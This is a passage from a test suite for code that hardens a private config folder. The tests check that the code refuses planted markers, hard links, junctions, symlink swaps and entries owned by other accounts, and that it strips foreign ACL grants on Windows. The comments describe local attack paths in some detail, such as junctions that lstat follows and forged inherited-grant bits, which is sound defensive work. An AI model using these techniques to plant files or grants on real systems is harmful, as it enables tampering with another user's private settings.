    const transcript = write(path.join(config, 'projects', 'p', 'session.jsonl'), 0o664);
    fs.linkSync(transcript, path.join(root, 'planted.jsonl'));
    // The cut's rename of the transcript's private copy over its name.
    vi.spyOn(fs.promises, 'rename').mockRejectedValueOnce(Object.assign(new Error('EIO: forced by test, rename'), { code: 'EIO' }));

    // The two 0755 folders above the transcript were closed before the cut failed.
    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({
      kind: 'incomplete',
      changed: 2,
      failures: 1,
      failure: { kind: 'entry', entry: transcript, code: 'EIO' },
    });
    expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
  });

  it('does not count a marker root owns, and refuses it as an entry that isn’t the user’s', async () => {
    const roots = write(path.join(config, HARD_LINKS_CUT_MARKER), 0o600, MARKER_BODY);
    control.ownedByRoot = new Set([roots]);

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner', entry: roots });
    expect(fs.existsSync(path.join(config, `${HARD_LINKS_CUT_MARKER}.done`))).toBe(false);
  });

  it('does not count a marker another account planted, and refuses it as an entry of theirs', async () => {
    const planted = write(path.join(config, HARD_LINKS_CUT_MARKER), 0o666, 'planted');
    control.ownedByAnotherAccount = new Set([planted]);

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner', entry: planted });
    expect(fs.existsSync(path.join(config, `${HARD_LINKS_CUT_MARKER}.done`))).toBe(false);
  });

  /* `.claude-mindshub` went back to 0755, so another account could add an
   * entry below config before the pin closed it again. */
  it('checks every entry again, whatever its marker, once the pin had to close the folder above again', async () => {
    const mindshub = folder(path.dirname(config), 0o755);
    const pin = () => pinPrivateDir(mindshub, { ...LINUX, allowHomeLink: false });
    write(path.join(config, 'settings.json'), 0o600);
    expect(pin().closedThisRun).toBe(true);
    expect(await checkPrivateTreeOnce(config, { ...LINUX, closedThisRun: true })).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    expect(pin().closedThisRun).toBe(false);
    expect(await checkPrivateTreeOnce(config, { ...LINUX, closedThisRun: false })).toEqual({ kind: 'already-tightened' });

    fs.chmodSync(mindshub, 0o755);
    const theirs = write(path.join(config, 'settings.local.json'), 0o644);
    control.ownedByAnotherAccount = new Set([theirs]);
    const { closedThisRun } = pin();

    expect(closedThisRun).toBe(true);
    expect(await checkPrivateTreeOnce(config, { ...LINUX, closedThisRun })).toEqual({ kind: 'refused', refusal: 'another-owner', entry: theirs });
  });

  /* exFAT or FAT on macOS, WSL's /mnt/c and vfat with fmask 0022 report group
   * or other bits on every file, the marker this check wrote included. */
  it('counts its marker on a filesystem that keeps no modes, so it walks once, and leaves no probe behind', async () => {
    write(path.join(config, 'settings.json'), 0o600);
    control.widenModes = true;
    const listings = () => control.lstatCalls.filter((entry) => entry === path.join(config, 'settings.json')).length;

    expect(await checkPrivateTreeOnce(config, LINUX)).toMatchObject({ kind: 'tightened' });
    const walked = listings();
    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'already-tightened' });

    expect(walked).toBeGreaterThan(0);
    expect(listings()).toBe(walked);
    expect(fs.readdirSync(config).filter((name) => name.startsWith('.cowork-mode-probe-'))).toEqual([]);
  });

  describe('on win32', () => {
    const USER = 'S-1-5-21-1-2-3-1001';
    const ANOTHER_ACCOUNT = 'S-1-5-21-9-9-9-1002';
    let originalSystemRoot: string | undefined;
    let ownerReads: string[][];
    /* What each `icacls /restore` set, with the folder it ran on. */
    let restores: RestoredEntryList[];
    beforeEach(() => {
      originalSystemRoot = process.env.SystemRoot;
      process.env.SystemRoot = 'C:\\Windows';
      ownerReads = [];
      restores = [];
    });
    afterEach(() => {
      if (originalSystemRoot === undefined) delete process.env.SystemRoot;
      else process.env.SystemRoot = originalSystemRoot;
    });

    /* whoami reports the user. PowerShell's owner read reports each path's
     * owner, the user's unless `owners` names another, or fails with
     * `failure`. Each of `removed` is removed while the read runs, and
     * reported `gone`. `icacls /save` writes the list `lists` gives the
     * entry, and `icacls /restore` records what it set in `restores`, or
     * fails when `restoreFails`. */
    function ownerAnswers({ owners = {}, removed = [], failure = null, lists = {}, restoreFails = false }: { owners?: Record<string, FakeOwner>; removed?: string[]; failure?: Error | string | null; lists?: Record<string, string>; restoreFails?: boolean } = {}): void {
      execFile.mockImplementation((cmd: string, args: string[], opts: { env?: Record<string, string> }, cb: (err: Error | null, stdout?: string) => void) => {
        if (cmd === ICACLS && args.includes('/save')) {
          if (lists[args[0]] === undefined) return cb(new Error(`no list for ${args[0]}`));
          writeSavedList(args, lists[args[0]]);
          return cb(null);
        }
        if (cmd === ICACLS) {
          const restored = restoredEntryList(args);
          if (restored !== undefined) restores.push(restored);
          return cb(restoreFails ? new Error('icacls failed') : null);
        }
        if (cmd === WHOAMI) return cb(null, whoamiAnswer(USER));
        if (cmd !== POWERSHELL) return cb(new Error(`not a System32 tool: ${cmd}`));
        const paths = ownerReadPaths(opts.env);
        if (paths === undefined) return cb(new Error('not the owner read'));
        ownerReads.push(paths);
        if (failure instanceof Error) return cb(failure);
        if (typeof failure === 'string') return cb(null, failure);
        for (const entry of removed) fs.rmSync(entry, { force: true });
        return cb(null, ownerReadAnswer(paths, (entry) => (removed.includes(entry) ? 'gone' : (owners[entry] ?? USER))));
      });
    }

    const ownerReadCalls = () => execFile.mock.calls.filter(([cmd]) => cmd === POWERSHELL) as [string, string[], { timeout: number; maxBuffer: number }][];

    it('refuses an entry two levels below the folder another account owns, naming it, after one owner read of every entry, and records no marker', async () => {
      const theirs = write(path.join(config, 'projects', 'p', 'session.jsonl'), 0o600);
      const settings = write(path.join(config, 'settings.json'), 0o600);
      ownerAnswers({ owners: { [theirs]: ANOTHER_ACCOUNT } });

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'another-owner', entry: theirs });

      const projects = path.join(config, 'projects');
      expect(ownerReads.map((paths) => [...paths].sort())).toEqual([[projects, path.join(projects, 'p'), theirs, settings].sort()]);
      expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
    });

    it('refuses a link below the folder, naming it, without reading any owner', async () => {
      const link = path.join(config, 'projects', 'linked');
      fs.mkdirSync(path.dirname(link), { recursive: true });
      fs.symlinkSync(folder(path.join(root, 'elsewhere'), 0o700), link);
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'link', entry: link });
      expect(execFile).not.toHaveBeenCalled();
    });

    /* libuv's lstat reports a junction as a link only when it leads to a drive
     * letter path, and follows one that leads to `\??\Volume{GUID}\`, which
     * any account can make, as a folder. Its folder lists it as a reparse
     * point, as it lists every one. */
    it('refuses a junction below the folder that lstat follows, to a folder elsewhere on the volume, as a link, without entering it or reading any owner', async () => {
      const junction = folder(path.join(config, 'projects', 'p'), 0o700);
      const inside = write(path.join(junction, 'session.jsonl'), 0o600);
      control.reparsePoints = new Map([[junction, path.join(root, 'elsewhere')]]);
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'link', entry: junction });

      expect(control.lstatCalls).not.toContain(inside);
      expect(execFile).not.toHaveBeenCalled();
      expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
    });

    it('refuses such a junction to a folder on another volume as a link, where the volume records no owner too', async () => {
      const junction = folder(path.join(config, 'projects'), 0o700);
      control.onAnotherDevice = new Set([junction]);
      control.reparsePoints = new Map([[junction, 'D:\\elsewhere']]);
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'link', entry: junction });
      expect(await checkPrivateTreeOnce(config, { ...WINDOWS, ownershipRecorded: false })).toEqual({ kind: 'refused', refusal: 'link', entry: junction });
      expect(execFile).not.toHaveBeenCalled();
    });

    it('returns a folder listed as a reparse point whose real path Windows can’t report as what kept it from finishing, without entering it', async () => {
      const junction = folder(path.join(config, 'projects'), 0o700);
      const inside = write(path.join(junction, 'session.jsonl'), 0o600);
      control.reparsePoints = new Map([[junction, null]]);
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'incomplete', changed: 0, failures: 1, failure: { kind: 'entry', entry: junction, code: 'ENOENT' } });

      expect(control.lstatCalls).not.toContain(inside);
      expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
    });

    /* A cloud folder, such as OneDrive's, is a reparse point too, but it holds
     * its entries where it is. The real path compared is the folder's own,
     * since %TEMP% on a CI runner, for one, carries an 8.3 short name. */
    it.each([
      ['the folder', () => config],
      ['the folder reached through a link above it', () => {
        fs.symlinkSync(path.join(root, 'repo'), path.join(root, 'alias'));
        return path.join(root, 'alias', '.claude-mindshub', 'config');
      }],
    ])('enters a folder listed as a reparse point whose real path is where it is listed, as a cloud folder’s is, below %s, and checks what is inside', async (_case, reached) => {
      const listedFrom = reached();
      const cloud = path.join(listedFrom, 'projects');
      fs.mkdirSync(cloud);
      const theirs = path.join(cloud, 'session.jsonl');
      fs.writeFileSync(theirs, '{}');
      control.reparsePoints = new Map([[cloud, path.join(config, 'projects')]]);
      ownerAnswers({ owners: { [theirs]: ANOTHER_ACCOUNT } });

      expect(await checkPrivateTreeOnce(listedFrom, WINDOWS)).toEqual({ kind: 'refused', refusal: 'another-owner', entry: theirs });
    });

    /* PowerShell's LinkType names every junction and symbolic link, whatever
     * Node's lstat made of it. */
    it('refuses an entry the owner read reports as a junction or a symbolic link, naming it, and records no marker', async () => {
      const linked = folder(path.join(config, 'projects'), 0o700);
      ownerAnswers({ owners: { [linked]: 'link' } });

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'link', entry: linked });
      expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
    });

    /* anton's walk compares the owner of a mount's top before it stays on its
     * device, so a mount another account owns is refused there too. */
    it('reads the owner of an entry on another volume, refuses another account’s, and never enters it', async () => {
      const mount = folder(path.join(config, 'projects'), 0o700);
      const inside = write(path.join(mount, 'session.jsonl'), 0o600);
      control.onAnotherDevice = new Set([mount]);
      ownerAnswers({ owners: { [mount]: ANOTHER_ACCOUNT } });

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'another-owner', entry: mount });

      expect(ownerReads).toEqual([[mount]]);
      expect(control.lstatCalls).not.toContain(inside);
    });

    /* Windows grants an entry's owner the read of its security unless the
     * entry's own list takes it away, so such an entry may be another
     * account's. */
    it('refuses an entry whose owner Windows will not show the user, naming it as possibly another account’s', async () => {
      const hidden = write(path.join(config, 'projects', 'hidden.jsonl'), 0o600);
      ownerAnswers({ owners: { [hidden]: 'denied' } });

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'owner-unreadable', entry: hidden });
    });

    it('refuses a folder below whose listing Windows denies, naming it as possibly another account’s', async () => {
      const denied = folder(path.join(config, 'projects'), 0o700);
      control.readdirFails = new Map([[denied, 'EPERM']]);
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'owner-unreadable', entry: denied });
      expect(execFile).not.toHaveBeenCalled();
    });

    it('refuses an entry whose lstat Windows denies, naming it as possibly another account’s', async () => {
      const hidden = write(path.join(config, 'projects', 'hidden.jsonl'), 0o600);
      control.lstatFails = new Map([[hidden, 'EPERM']]);
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'owner-unreadable', entry: hidden });
    });

    /* Where the volume records no owner, a denial says nothing about whose an
     * entry is, as no owner does. */
    it('passes over a folder whose listing Windows denies, and an entry whose lstat it denies, where the volume records no owner, and records its marker', async () => {
      const denied = folder(path.join(config, 'projects'), 0o700);
      const hidden = write(path.join(config, 'todos', 'hidden.json'), 0o600);
      control.readdirFails = new Map([[denied, 'EPERM']]);
      control.lstatFails = new Map([[hidden, 'EACCES']]);
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, { ...WINDOWS, ownershipRecorded: false })).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

      expect(execFile).not.toHaveBeenCalled();
      expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(true);
    });

    it('leaves out an entry removed before its owner was read', async () => {
      write(path.join(config, 'settings.json'), 0o600);
      const removed = write(path.join(config, 'session.tmp'), 0o600);
      ownerAnswers({ removed: [removed] });

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    });

    /* Get-Acl reports a path it can't find as gone, as it would one whose
     * name the UTF-8 list could not carry, or one whose `\\?\` form it
     * refused. Only Node's own answer can say the entry is gone. */
    it('refuses an entry Get-Acl reports gone that is still there, naming it as possibly another account’s, and records no marker', async () => {
      const unreached = write(path.join(config, 'projects', 'p', 'session.jsonl'), 0o600);
      ownerAnswers({ owners: { [unreached]: 'gone' } });

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'owner-unreadable', entry: unreached });
      expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
    });

    it('refuses an entry its folder lists but Node can’t reach, naming it, without reading any owner', async () => {
      const unreachable = write(path.join(config, 'projects', 'name-with-a-lone-surrogate'), 0o600);
      control.lstatMissing = new Set([unreachable]);
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'owner-unreadable', entry: unreachable });
      expect(execFile).not.toHaveBeenCalled();
    });

    /* Only a path long enough to need `\\?\` gets it, so a Windows PowerShell
     * that refused the prefix would refuse only such paths, never every task.
     * Win32 needs it from 260 characters, or from 248 in the folder part. */
    it('gives the owner read `\\\\?\\` on each path of 248 characters or more, and on no shorter one', async () => {
      const deep = write(path.join(config, 'projects', 'p'.repeat(120), 's'.repeat(120), 'session.jsonl'), 0o600);
      const atLimit = write(path.join(config, 'a'.repeat(248 - config.length - 1)), 0o600);
      const belowLimit = write(path.join(config, 'b'.repeat(247 - config.length - 1)), 0o600);
      expect([deep.length > 260, atLimit.length, belowLimit.length]).toEqual([true, 248, 247]);
      namespacedPaths.asOnWindows = true;
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

      expect(ownerReads[0]).toEqual(expect.arrayContaining([`\\\\?\\${deep}`, `\\\\?\\${atLimit}`, belowLimit]));
      expect(ownerReads[0]).not.toContain(deep);
      expect(ownerReads[0]).not.toContain(`\\\\?\\${belowLimit}`);
    });

    /* Node reaches paths past Windows' 260 characters, which the walk of
     * Windows PowerShell 5.1 could not; its owner read gets each one with
     * `\\?\`, which the real Windows job checks. */
    it('checks an entry whose path passes 260 characters', async () => {
      const deep = path.join(config, 'projects', 'p'.repeat(120), 's'.repeat(120), 'session.jsonl');
      expect(deep.length).toBeGreaterThan(260);
      write(deep, 0o600);
      ownerAnswers({ owners: { [deep]: ANOTHER_ACCOUNT } });

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'another-owner', entry: deep });
      expect(ownerReads[0]).toContain(deep);
    });

    /* A large config holds thousands of entries; another account's cannot be
     * hidden by making a normal one run out of time. */
    it('gives the owner read a time limit and an output limit that grow with the number of entries', async () => {
      for (let index = 0; index < 200; index += 1) write(path.join(config, 'todos', `${index}.json`), 0o600);
      ownerAnswers();

      await checkPrivateTreeOnce(config, WINDOWS);

      const [[, , opts]] = ownerReadCalls();
      expect(ownerReads[0]).toHaveLength(201);
      expect(opts.timeout).toBe(30_000 + 201 * 50);
      expect(opts.maxBuffer).toBe(1024 * 1024 + 201 * 4 * 1024);
    });

    it('records its marker when every entry is the user’s, and walks no more once the caller reads that the marker is the user’s', async () => {
      write(path.join(config, 'settings.json'), 0o600);
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
      execFile.mockClear();
      const marker = path.join(config, HARD_LINKS_CUT_MARKER);
      expect(await checkPrivateTreeOnce(config, { ...WINDOWS, markerOwners: new Map([[marker, 'accepted']]) })).toEqual({ kind: 'already-tightened' });

      expect(execFile).not.toHaveBeenCalled();
    });

    /* While the folder above was open, as before the upgrade or once its
     * inheritance came back, another account could add an entry below config,
     * or rename one of the user's files there to the marker's name. */
    it('walks again, though the caller read that the marker is the user’s, when the caller had to apply the list in this run', async () => {
      const marker = write(path.join(config, HARD_LINKS_CUT_MARKER), 0o600, MARKER_BODY);
      const theirs = write(path.join(config, 'settings.local.json'), 0o600);
      ownerAnswers({ owners: { [theirs]: ANOTHER_ACCOUNT } });
      const accepted = new Map([[marker, 'accepted' as const]]);

      expect(await checkPrivateTreeOnce(config, { ...WINDOWS, markerOwners: accepted })).toEqual({ kind: 'already-tightened' });
      expect(await checkPrivateTreeOnce(config, { ...WINDOWS, markerOwners: accepted, closedThisRun: true })).toEqual({ kind: 'refused', refusal: 'another-owner', entry: theirs });
    });

    /* Node has no O_NOFOLLOW on Windows, so an open there follows a link. */
    it('does not count a link at the marker’s name, on a volume that records no owner, where an open follows the link, and refuses it as a link', async () => {
      const elsewhere = write(path.join(root, 'marker-shaped'), 0o600, MARKER_BODY);
      const link = path.join(config, HARD_LINKS_CUT_MARKER);
      fs.symlinkSync(elsewhere, link);
      control.openFollowsLinks = true;
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, { ...WINDOWS, ownershipRecorded: false })).toEqual({ kind: 'refused', refusal: 'link', entry: link });
    });

    it('does not count a file at the marker’s name swapped for a link between its lstat and its open, where an open follows the link', async () => {
      const elsewhere = write(path.join(root, 'marker-shaped'), 0o600, MARKER_BODY);
      const marker = write(path.join(config, HARD_LINKS_CUT_MARKER), 0o600, 'a log line\n');
      control.openFollowsLinks = true;
      control.replaceBeforeOpen = { entry: marker, by: { linkTo: elsewhere } };
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, { ...WINDOWS, ownershipRecorded: false })).toEqual({ kind: 'refused', refusal: 'link', entry: marker });
    });

    it('does not count a marker whose owner the caller found to be another account’s, and refuses it as an entry of theirs', async () => {
      const planted = write(path.join(config, HARD_LINKS_CUT_MARKER), 0o600, MARKER_BODY);
      ownerAnswers({ owners: { [planted]: ANOTHER_ACCOUNT } });

      expect(await checkPrivateTreeOnce(config, { ...WINDOWS, markerOwners: new Map([[planted, 'another-owner']]) })).toEqual({ kind: 'refused', refusal: 'another-owner', entry: planted });
      expect(ownerReads).toEqual([[planted]]);
    });

    it('refuses a marker whose owner Windows would not show the user, naming it, without walking', async () => {
      const planted = write(path.join(config, HARD_LINKS_CUT_MARKER), 0o600, MARKER_BODY);
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, { ...WINDOWS, markerOwners: new Map([[planted, 'owner-unreadable']]) })).toEqual({ kind: 'refused', refusal: 'owner-unreadable', entry: planted });
      expect(execFile).not.toHaveBeenCalled();
    });

    it('walks again when no owner read judged the marker, and keeps it as the user’s once the walk does', async () => {
      const marker = write(path.join(config, HARD_LINKS_CUT_MARKER), 0o600, MARKER_BODY);
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

      expect(ownerReads).toEqual([[marker]]);
      expect(fs.existsSync(path.join(config, `${HARD_LINKS_CUT_MARKER}.done`))).toBe(false);
    });

    it.each([
      ['a second name of one of the user’s files', () => fs.linkSync(write(path.join(root, 'notes.md'), 0o600, MARKER_BODY), path.join(config, HARD_LINKS_CUT_MARKER))],
      ['a file that holds no marker body', () => write(path.join(config, HARD_LINKS_CUT_MARKER), 0o600, 'a log line\n')],
    ])('does not count %s at the marker’s name, even one the user owns', async (_case, plant) => {
      plant();
      ownerAnswers();
      const accepted = new Map([[path.join(config, HARD_LINKS_CUT_MARKER), 'accepted' as const]]);

      expect(await checkPrivateTreeOnce(config, { ...WINDOWS, markerOwners: accepted })).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

      expect(ownerReads).toHaveLength(1);
      expect(fs.existsSync(path.join(config, `${HARD_LINKS_CUT_MARKER}.done`))).toBe(true);
    });

    it.each([
      ['PowerShell fails', new Error('powershell failed'), false],
      ['the answer is not one it knows', 'True\r\n', false],
      ['PowerShell runs out of time', Object.assign(new Error('Command failed: powershell.exe'), { killed: true, signal: 'SIGTERM' }), true],
    ])('returns that Windows could not report the owners, records no marker, and walks again, when %s', async (_case, failure, timedOut) => {
      write(path.join(config, 'settings.json'), 0o600);
      ownerAnswers({ failure });

      const expected = { kind: 'incomplete', changed: 0, failures: 1, failure: { kind: 'owners', timedOut } };
      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual(expected);
      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual(expected);

      expect(ownerReads).toHaveLength(2);
      expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
      expect(warnings('private_files_could_not_check_every_entry_below_a_private_folder')).toHaveLength(2);
    });

    it('returns the entry it could not list, with its error code', async () => {
      const broken = folder(path.join(config, 'projects'), 0o700);
      control.readdirFails = new Map([[broken, 'EIO']]);
      ownerAnswers();

      expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'incomplete', changed: 0, failures: 1, failure: { kind: 'entry', entry: broken, code: 'EIO' } });
      expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
    });

    /* A volume with no access lists, or one that records no owner, reports the
     * same foreign owner for every entry. */
    it('compares no owners where the volume records none, still refuses a link, and counts its marker without an owner', async () => {
      write(path.join(config, 'settings.json'), 0o600);
      ownerAnswers({ owners: { [path.join(config, 'settings.json')]: 'WD' } });
      const noOwners = { ...WINDOWS, ownershipRecorded: false };

      expect(await checkPrivateTreeOnce(config, noOwners)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
      expect(await checkPrivateTreeOnce(config, noOwners)).toEqual({ kind: 'already-tightened' });
      expect(execFile).not.toHaveBeenCalled();

      fs.rmSync(path.join(config, HARD_LINKS_CUT_MARKER));
      const link = path.join(config, 'linked');
      fs.symlinkSync(folder(path.join(root, 'elsewhere'), 0o700), link);
      expect(await checkPrivateTreeOnce(config, noOwners)).toEqual({ kind: 'refused', refusal: 'link', entry: link });
    });

    it('does nothing for a missing folder', async () => {
      expect(await checkPrivateTreeOnce(path.join(root, 'missing'), WINDOWS)).toEqual({ kind: 'skipped', reason: 'missing' });
      expect(execFile).not.toHaveBeenCalled();
    });

    describe('a grant to another account placed on an entry below', () => {
      /* What an entry below inherits from the owner-only folder. */
      const INHERITED_BELOW = `(A;ID;FA;;;SY)(A;ID;FA;;;BA)(A;ID;FA;;;${USER})`;
      /* What a folder below config inherits: the same grants, passed on to what it holds. */
      const INHERITED_FOLDER = `(A;OICIID;FA;;;SY)(A;OICIID;FA;;;BA)(A;OICIID;FA;;;${USER})`;
      /* Get-Acl's descriptor for an entry the user owns whose own list is `list`. */
      const descriptor = (list: string) => ({ sddl: `O:${USER}G:${USER}${list}` });
      const REMOVING = 'private_files_removes_grants_to_other_accounts_below_a_private_folder';

      /* An inherited full-control grant includes the right to change an
       * entry's list, so another account could add a grant of its own to an
       * entry below config while an older build left the folder open. The
       * owner-only list replaces only the folder's own list, and Windows' default
       * bypass traverse checking would let that account open the entry by its
       * full path, and add a hook to Claude Code's settings. */
      it('removes it from that entry’s own list, keeps the entry’s deny entry and what it inherits, and records the marker', async () => {
        const settings = write(path.join(config, 'settings.json'), 0o600);
        const list = `D:AI(D;;0x2;;;NS)(A;;FA;;;${ANOTHER_ACCOUNT})${INHERITED_BELOW}`;
        ownerAnswers({ owners: { [settings]: descriptor(list) }, lists: { [settings]: list } });

        expect(await checkPrivateTreeOnce(config, { ...WINDOWS, closedThisRun: true })).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(restores).toEqual([{ parent: config, name: '\ufeffsettings.json', sddl: `D:AI(D;;0x2;;;NS)${INHERITED_BELOW}` }]);
        expect(execFile.mock.calls.filter(([cmd]) => cmd === ICACLS).map(([, args]) => (args as string[]).filter((arg) => !arg.includes(`${path.sep}cowork-acl-`)))).toEqual([
          [settings, '/save', '/L', '/Q'],
          [config, '/restore', '/L', '/Q'],
        ]);
        expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(true);
        expect(warnings(REMOVING).map((call) => call[4])).toEqual([{ count: 1 }]);
      });

      it.each([
        ['another account’s SID, on a file', `D:AI(A;;0x1200a9;;;${ANOTHER_ACCOUNT})${INHERITED_BELOW}`, `D:AI${INHERITED_BELOW}`],
        ['LOCAL SERVICE, by its alias, inherited below a folder', `D:AI(A;OICI;FA;;;LS)${INHERITED_BELOW}`, `D:AI${INHERITED_BELOW}`],
        ['every account, by a condition', `D:AI(XA;;FA;;;WD;(Member_of {SID(WD)}))${INHERITED_BELOW}`, `D:AI${INHERITED_BELOW}`],
        ['every account, by a deny entry with a condition, which goes as an entry this can’t read', `D:AI(D;;0x2;;;NS)(XD;;FA;;;WD;(Member_of {SID(WD)}))${INHERITED_BELOW}`, `D:AI(D;;0x2;;;NS)${INHERITED_BELOW}`],
        ['every account, by a list that admits everyone', 'D:NO_ACCESS_CONTROL', 'D:'],
        ['another account, on a list protected from its folder’s', `D:PAI(A;;FA;;;${ANOTHER_ACCOUNT})(A;;FA;;;${USER})`, `D:PAI(A;;FA;;;${USER})`],
      ])('removes a grant to %s', async (_case, list, kept) => {
        const entry = write(path.join(config, 'projects', 'p', 'session.jsonl'), 0o600);
        ownerAnswers({ owners: { [entry]: descriptor(list) }, lists: { [entry]: list } });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(restores).toEqual([{ parent: path.dirname(entry), name: '\ufeffsession.jsonl', sddl: kept }]);
      });

      /* OWNER RIGHTS stands for the entry's owner, whom the same read has
       * accepted, and Python's os.mkdir(mode=0o700) grants a folder's owner
       * only through it. */
      it.each([
        ['OWNER RIGHTS, as Python’s os.mkdir(mode=0o700) gives a folder', 'D:P(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;OW)'],
        ['SYSTEM, Administrators and the user, by their SIDs', `D:PAI(A;;FA;;;S-1-5-18)(A;;FA;;;S-1-5-32-544)(A;;FA;;;${USER})`],
        ['a deny entry for another account', `D:AI(D;;FA;;;${ANOTHER_ACCOUNT})${INHERITED_BELOW}`],
      ])('leaves a list that grants %s as it is', async (_case, list) => {
        const entry = write(path.join(config, 'projects', 'p', 'session.jsonl'), 0o600);
        ownerAnswers({ owners: { [entry]: descriptor(list) }, lists: { [entry]: list } });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(execFile.mock.calls.filter(([cmd]) => cmd === ICACLS)).toEqual([]);
        expect(warnings(REMOVING)).toEqual([]);
      });

      /* A folder's new list reaches every entry below it. An entry whose
       * saved list no longer holds the grant, as when it was removed after
       * the owner read, is left as it is. */
      it('removes the grant from a folder before the entries below it, and leaves one whose saved list no longer holds one', async () => {
        const projects = folder(path.join(config, 'projects'), 0o700);
        const session = write(path.join(projects, 'p.jsonl'), 0o600);
        const removedSince = write(path.join(projects, 'q.jsonl'), 0o600);
        const folderList = `D:AI(A;OICI;FA;;;LS)${INHERITED_FOLDER}`;
        const fileList = `D:AI(A;;FA;;;${ANOTHER_ACCOUNT})(A;ID;FA;;;LS)${INHERITED_BELOW}`;
        ownerAnswers({
          owners: { [projects]: descriptor(folderList), [session]: descriptor(fileList), [removedSince]: descriptor(fileList) },
          lists: { [projects]: folderList, [session]: fileList, [removedSince]: `D:AI${INHERITED_BELOW}` },
        });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(restores).toEqual([
          { parent: config, name: '\ufeffprojects', sddl: `D:AI${INHERITED_FOLDER}` },
          { parent: projects, name: '\ufeffp.jsonl', sddl: `D:AI${INHERITED_BELOW}` },
        ]);
      });

      /* What the icacls calls ran on, without the file each call saved to or
       * restored from. */
      const icaclsTargets = () => execFile.mock.calls.filter(([cmd]) => cmd === ICACLS).map(([, args]) => (args as string[])[0]);

      /* Windows passes the folder's new list to each entry below it whose list
       * isn't protected from its folder's, so an entry whose grant only comes
       * from its folder's list needs no change of its own. */
      it('removes a grant from the folder that passes it down, and changes nothing below that only inherits it', async () => {
        const projects = folder(path.join(config, 'projects'), 0o700);
        const session = write(path.join(projects, 'p.jsonl'), 0o600);
        const folderList = `D:AI(A;OICI;FA;;;LS)${INHERITED_FOLDER}`;
        const fileList = `D:AI(A;ID;FA;;;LS)${INHERITED_BELOW}`;
        ownerAnswers({ owners: { [projects]: descriptor(folderList), [session]: descriptor(fileList) }, lists: { [projects]: folderList, [session]: fileList } });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(icaclsTargets()).toEqual([projects, config]);
        expect(restores).toEqual([{ parent: config, name: '\ufeffprojects', sddl: `D:AI${INHERITED_FOLDER}` }]);
      });

      /* Windows writes an entry's inherited entries only from its folder's
       * list, but the `ID` mark is a bit of the entry like any other, and an
       * account that can change the entry's list can write it with the mark
       * set. Here `projects` and `p` hold the user's own protected list, which
       * passes no grant to another account down. */
      it.each([
        ['on a file whose folder\u2019s list passes no such grant down', `D:AI(A;ID;FA;;;${ANOTHER_ACCOUNT})${INHERITED_BELOW}`, `D:AI${INHERITED_BELOW}`],
